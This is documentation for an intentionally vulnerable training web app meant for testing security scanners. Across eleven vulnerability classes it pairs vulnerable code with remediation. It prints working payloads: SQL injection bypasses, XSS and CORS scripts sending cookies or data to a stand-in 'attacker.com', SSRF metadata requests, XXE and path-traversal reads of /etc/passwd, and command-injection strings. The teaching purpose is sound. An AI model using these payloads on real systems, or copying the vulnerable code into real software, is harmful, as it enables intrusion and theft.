# Vulnerability Documentation

This document provides detailed information about each vulnerability type implemented in this application, including how they work, how to exploit them, and how to fix them in real applications.

## Table of Contents

1. [SQL Injection](#sql-injection)
2. [Cross-Site Scripting (XSS)](#cross-site-scripting-xss)
3. [Cross-Site Request Forgery (CSRF)](#cross-site-request-forgery-csrf)
4. [Server-Side Request Forgery (SSRF)](#server-side-request-forgery-ssrf)
5. [XML External Entity (XXE)](#xml-external-entity-xxe)
6. [Path Traversal](#path-traversal)
7. [Command Injection](#command-injection)
8. [LDAP Injection](#ldap-injection)
9. [Open Redirect](#open-redirect)
10. [Insecure Headers](#insecure-headers)
11. [CORS Misconfiguration](#cors-misconfiguration)

---

## SQL Injection

### Description
SQL Injection occurs when user input is directly concatenated into SQL queries without proper sanitization or parameterization, allowing attackers to manipulate the query logic.

### Vulnerable Endpoints

#### 1. `/sql/login` - Login Bypass
**Vulnerable Code:**
```javascript
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

**Exploitation:**
- Username: `admin' OR '1'='1'--`
- Password: `anything`

**Result:** Bypasses authentication by making the WHERE clause always true.

#### 2. `/sql/search` - Data Extraction
**Vulnerable Code:**
```javascript
const query = `SELECT * FROM products WHERE name LIKE '%${searchTerm}%'`;
```

**Exploitation:**
```sql
' UNION SELECT id, username, password, email FROM users--
```

**Result:** Extracts data from other tables (users table in this case).

#### 3. `/sql/user` - User Enumeration
**Vulnerable Code:**
```javascript
const query = `SELECT * FROM users WHERE id = ${userId}`;
```

**Exploitation:**
```sql
1 OR 1=1
1 UNION SELECT id, username, password, email, role, balance FROM users
```

**Result:** Access to all users or specific user data.

### Impact
- Authentication bypass
- Unauthorized data access
- Data modification or deletion
- Complete database compromise

### Remediation
```javascript
// Use parameterized queries
db.get('SELECT * FROM users WHERE username = ? AND password = ?', [username, password]);

// Or use an ORM
User.findOne({ where: { username, password } });
```

---

## Cross-Site Scripting (XSS)

### Description
XSS allows attackers to inject malicious scripts into web pages viewed by other users.

### Types Implemented

#### 1. Reflected XSS - `/xss/reflected`
**Vulnerable Code:**
```javascript
res.send(`<p>Hello, ${name}!</p>`);
```

**Exploitation:**
```
?name=<script>alert('XSS')</script>
?name=<img src=x onerror="alert(document.cookie)">
```

**Impact:** Immediate execution when victim clicks malicious link.

#### 2. Stored XSS - `/xss/stored`
**Vulnerable Code:**
```javascript
// Storing unsanitized input
db.run('INSERT INTO comments (content) VALUES (?)', [content]);

// Displaying without escaping
commentsHtml += `<p>${comment.content}</p>`;
```

**Exploitation:**
Post a comment with:
```html
<script>
  fetch('https://attacker.com/steal?cookie=' + document.cookie);
</script>
```

**Impact:** Affects all users who view the page. Persistent.

#### 3. DOM-based XSS - `/xss/dom`
**Vulnerable Code:**
```javascript
document.getElementById('output').innerHTML = decodeURIComponent(location.hash.substring(1));
```

**Exploitation:**
```
/xss/dom#<img src=x onerror="alert('XSS')">
```

**Impact:** Client-side only, doesn't touch the server.

### Impact
- Session hijacking (stealing cookies)
- Keylogging
- Phishing
- Malware distribution
- Account takeover

### Remediation
```javascript
// Server-side: Use templating engines with auto-escaping
res.render('page', { name: escapeHtml(name) });

// Client-side: Use textContent instead of innerHTML
element.textContent = userInput;

// Or sanitize with DOMPurify
element.innerHTML = DOMPurify.sanitize(userInput);
```

---

## Cross-Site Request Forgery (CSRF)

### Description
CSRF tricks authenticated users into performing unwanted actions on a web application.

### Vulnerable Endpoints

#### 1. `/csrf/transfer` - Money Transfer
**Vulnerable Code:**
```javascript
router.post('/transfer', (req, res) => {
  // No CSRF token validation!
  const { to, amount } = req.body;
  transferMoney(currentUser, to, amount);
});
```

**Exploitation:**
Attacker creates malicious page:
```html
<form action="http://localhost:3000/csrf/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="1000">
</form>
<script>document.forms[0].submit();</script>
```

#### 2. `/csrf/change-email` - Account Takeover
**Attack:** Same pattern, changes victim's email to attacker-controlled address.

#### 3. `/csrf/delete-account` - Destructive Action
**Attack:** Can trigger account deletion without user consent.

### Impact
- Unauthorized fund transfers
- Account modifications
- Data deletion
- Privilege escalation

### Remediation
```javascript
// 1. Use CSRF tokens
const csrf = require('csurf');
app.use(csrf());

// 2. In forms
<input type="hidden" name="_csrf" value="<%= csrfToken %>">

// 3. Verify in handlers
if (req.body._csrf !== req.session.csrfToken) {
  return res.status(403).send('Invalid CSRF token');
}

// 4. Use SameSite cookies
res.cookie('session', token, { sameSite: 'strict' });
```

---

## Server-Side Request Forgery (SSRF)

### Description
SSRF allows attackers to make the server send requests to arbitrary URLs, potentially accessing internal resources.

### Vulnerable Endpoints

#### 1. `/ssrf/fetch` - URL Fetcher
**Vulnerable Code:**
```javascript
const response = await axios.get(url);  // No URL validation!
```

**Exploitation:**
```
?url=http://localhost:3000/admin
?url=http://169.254.169.254/latest/meta-data/  (AWS metadata)
?url=http://internal-db:5432/
```

#### 2. `/ssrf/proxy` - Open Proxy
**Attack:** Can be used to scan internal network, access cloud metadata, or bypass IP restrictions.

#### 3. `/ssrf/webhook` - Webhook Callback
**Exploitation:**
Send webhook to internal services:
```json
{
  "webhook_url": "http://internal-admin:8080/delete-everything"
}
```

### Impact
- Access to internal services
- Cloud metadata access (AWS, Azure, GCP credentials)
- Port scanning internal network
- Bypass firewall rules
- Read local files (with file:// protocol)

### Remediation
```javascript
// 1. Whitelist allowed domains
const allowedDomains = ['example.com', 'trusted-api.com'];
const url = new URL(requestedUrl);
if (!allowedDomains.includes(url.hostname)) {
  throw new Error('Domain not allowed');
}

// 2. Blacklist internal IPs
const isPrivateIP = (ip) => {
  return ip.match(/^(10|172\.(1[6-9]|2[0-9]|3[01])|192\.168)\./);
};

// 3. Disable redirects
axios.get(url, { maxRedirects: 0 });

// 4. Use DNS rebinding protection
```

---

## XML External Entity (XXE)

### Description
XXE attacks exploit XML parsers that process external entity references.

### Vulnerable Endpoints

#### 1. `/xxe/parse` - XML Parser
**Vulnerable Code:**
```javascript
const parser = new xml2js.Parser();  // Default settings
```

**Exploitation:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
</user>
```

#### 2. `/xxe/svg` - SVG Processing
**Exploitation:**
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg><text>&xxe;</text></svg>
```

### Impact
- Local file disclosure
- SSRF attacks
- Denial of Service (Billion Laughs attack)
- Remote code execution (in rare cases)

### Remediation
```javascript
// 1. Disable external entities
const parser = new xml2js.Parser({
  explicitRoot: true,
  // In libxml, disable entities
});

// 2. Use safe XML libraries
// 3. Validate and sanitize XML input
// 4. Use JSON instead of XML when possible
```

---

## Path Traversal

### Description
Path traversal allows attackers to access files outside the intended directory.

### Vulnerable Endpoints

#### 1. `/files/download` - File Download
**Vulnerable Code:**
```javascript
const filePath = path.join(publicFilesDir, filename);  // No validation!
fs.readFileSync(filePath);
```

**Exploitation:**
```
?file=../package.json
?file=../../etc/passwd
?file=../database/vulnerable.db
?file=..%2f..%2fetc%2fpasswd  (URL encoded)
?file=....//....//etc/passwd  (double encoding bypass)
```

#### 2. `/files/read` - Direct File Read
**Exploitation:** Even more direct - can read any file on the system.

### Impact
- Source code disclosure
- Configuration file access (database credentials, API keys)
- Access to sensitive system files
- Information gathering for further attacks

### Remediation
```javascript
// 1. Whitelist allowed files
const allowedFiles = ['file1.txt', 'file2.pdf'];
if (!allowedFiles.includes(filename)) {
  throw new Error('File not allowed');
}

// 2. Validate resolved path is within allowed directory
const resolvedPath = path.resolve(publicDir, filename);
if (!resolvedPath.startsWith(publicDir)) {
  throw new Error('Path traversal attempt detected');
}

// 3. Remove path separators from input
filename = filename.replace(/[\/\\]/g, '');

// 4. Use file IDs instead of names
const fileMap = { '1': 'file1.txt', '2': 'file2.pdf' };
const filename = fileMap[fileId];
```

---

## Command Injection

### Description
Command injection occurs when user input is passed to system shell commands without proper sanitization.

### Vulnerable Endpoints

#### 1. `/cmd/ping` - Ping Utility
**Vulnerable Code:**
```javascript
const command = `ping -c 4 ${host}`;
exec(command);
```

**Exploitation:**
```
?host=127.0.0.1; ls -la
?host=127.0.0.1 && cat /etc/passwd
?host=127.0.0.1 | whoami
?host=$(whoami)
?host=`id`
```

#### 2. `/cmd/dns` - DNS Lookup
**Exploitation:** Same patterns with nslookup command.

#### 3. `/cmd/sysinfo` - Direct Command Execution
**Most Dangerous:** Accepts entire command from user.

### Impact
- Complete server compromise
- Data exfiltration
- Reverse shells
- Lateral movement in network
- Data destruction

### Remediation
```javascript
// 1. NEVER use exec/shell with user input
// 2. Use safe APIs instead
const { execFile } = require('child_process');
execFile('ping', ['-c', '4', host]);  // Arguments are not interpreted by shell

// 3. Whitelist input
const validHosts = ['localhost', '8.8.8.8'];
if (!validHosts.includes(host)) {
  throw new Error('Invalid host');
}

// 4. Validate input format
if (!/^[a-zA-Z0-9.-]+$/.test(host)) {
  throw new Error('Invalid characters');
}

// 5. Use libraries instead of shell commands
// Use 'ping' npm package instead of shell command
```

---

## LDAP Injection

### Description
LDAP injection exploits applications that construct LDAP queries with user input.

### Vulnerable Endpoints

#### 1. `/ldap/login` - Authentication Bypass
**Vulnerable Code:**
```javascript
const filter = `(&(uid=${username})(password=${password}))`;
```

**Exploitation:**
```
Username: *
Password: *

Username: admin)(&
Password: anything

Username: *)(uid=*
Password: any
```

#### 2. `/ldap/search` - Directory Search
**Exploitation:**
```
?name=*  (all users)
?name=*)(|(uid=*  (OR injection)
```

### Impact
- Authentication bypass
- Unauthorized data access
- User enumeration
- Information disclosure

### Remediation
```javascript
// 1. Escape LDAP special characters
function escapeLDAP(str) {
  return str.replace(/[*()\\]/g, '\\$&');
}

const filter = `(&(uid=${escapeLDAP(username)})(password=${escapeLDAP(password)}))`;

// 2. Use LDAP libraries with built-in escaping
// 3. Validate input format
if (!/^[a-zA-Z0-9]+$/.test(username)) {
  throw new Error('Invalid username format');
}
```

---

## Open Redirect

### Description
Open redirect vulnerabilities allow attackers to redirect users to arbitrary external sites.

### Vulnerable Endpoints

#### 1. `/redirect` - Simple Redirect
**Vulnerable Code:**
```javascript
res.redirect(url);  // No validation!
```

**Exploitation:**
```
?url=https://evil.com
?url=//evil.com  (protocol-relative)
?url=javascript:alert('XSS')
```

#### 2. `/login?next=` - Post-Login Redirect
**Attack Scenario:**
1. Attacker sends: `https://legit-site.com/login?next=https://fake-legit-site.com/login`
2. User logs in on real site
3. Gets redirected to fake site
4. Fake site: "Session expired, login again"
5. User enters credentials on fake site
6. Attacker steals credentials

#### 3. `/oauth/callback` - OAuth Redirect
**Exploitation:** Steal authorization codes:
```
?redirect_uri=https://attacker.com/steal&state=abc
```

### Impact
- Phishing attacks
- OAuth token theft
- Reputation damage
- Malware distribution

### Remediation
```javascript
// 1. Whitelist allowed domains
const allowedDomains = ['example.com', 'sub.example.com'];
const url = new URL(redirectUrl);
if (!allowedDomains.includes(url.hostname)) {
  return res.redirect('/');
}

// 2. Use relative paths only
if (redirectUrl.startsWith('http')) {
  return res.redirect('/');
}

// 3. Use indirect reference
const redirectMap = { 'home': '/', 'profile': '/profile' };
const target = redirectMap[redirectKey] || '/';

// 4. Warn users about external redirects
if (isExternal(url)) {
  return res.render('redirect-warning', { url });
}
```

---

## Insecure Headers

### Description
Missing security headers leave applications vulnerable to various attacks.

### Missing Headers in This App

1. **X-Frame-Options**: Missing
   - **Impact:** Clickjacking attacks
   - **Fix:** `res.setHeader('X-Frame-Options', 'DENY');`

2. **X-Content-Type-Options**: Missing
   - **Impact:** MIME-type sniffing attacks
   - **Fix:** `res.setHeader('X-Content-Type-Options', 'nosniff');`

3. **Content-Security-Policy**: Missing
   - **Impact:** XSS attacks easier to exploit
   - **Fix:** `res.setHeader('Content-Security-Policy', "default-src 'self'");`

4. **Strict-Transport-Security**: Missing
   - **Impact:** MITM attacks, protocol downgrade
   - **Fix:** `res.setHeader('Strict-Transport-Security', 'max-age=31536000');`

5. **Information Disclosure**: Present
   - **Issue:** `Server` and `X-Powered-By` headers reveal technology stack
   - **Fix:** Remove or obfuscate these headers

### Remediation
```javascript
// Use helmet middleware
const helmet = require('helmet');
app.use(helmet());

// Or set manually
app.use((req, res, next) => {
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-XSS-Protection', '1; mode=block');
  res.setHeader('Strict-Transport-Security', 'max-age=31536000; includeSubDomains');
  res.setHeader('Content-Security-Policy', "default-src 'self'");
  res.removeHeader('X-Powered-By');
  next();
});
```

---

## CORS Misconfiguration

### Description
Overly permissive CORS policies allow malicious sites to make authenticated requests.

### Vulnerable Configuration
```javascript
res.setHeader('Access-Control-Allow-Origin', '*');
res.setHeader('Access-Control-Allow-Credentials', 'true');
```

**Problem:** Allows ANY origin to make authenticated requests!

### Attack Scenario
```javascript
// Attacker's site
fetch('http://localhost:3000/api/user-data', {
  credentials: 'include'  // Send cookies
}).then(r => r.json())
  .then(data => {
    // Send stolen data to attacker
    fetch('https://attacker.com/steal', {
      method: 'POST',
      body: JSON.stringify(data)
    });
  });
```

### Impact
- Data theft
- CSRF attacks
- Session hijacking

### Remediation
```javascript
// 1. Whitelist specific origins
const allowedOrigins = ['https://example.com', 'https://app.example.com'];

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (allowedOrigins.includes(origin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
  }
  next();
});

// 2. Never use * with credentials
// 3. Be specific with allowed methods and headers
res.setHeader('Access-Control-Allow-Methods', 'GET, POST');
res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

// 4. Don't allow credentials unless absolutely necessary
// If you must, never use wildcard origin
```

---

## Testing Checklist

Use this checklist to verify your scanner detects all vulnerabilities:

- [ ] SQL Injection (3 endpoints)
- [ ] Reflected XSS
- [ ] Stored XSS
- [ ] DOM-based XSS
- [ ] CSRF (3 endpoints)
- [ ] SSRF (3+ endpoints)
- [ ] XXE (2+ endpoints)
- [ ] Path Traversal (3 endpoints)
- [ ] Command Injection (4 endpoints)
- [ ] LDAP Injection (3 endpoints)
- [ ] Open Redirect (4+ endpoints)
- [ ] Missing X-Frame-Options
- [ ] Missing X-Content-Type-Options
- [ ] Missing CSP
- [ ] Missing HSTS
- [ ] Information disclosure (Server header)
- [ ] CORS misconfiguration

---

## Additional Resources

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [CWE Top 25](https://cwe.mitre.org/top25/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
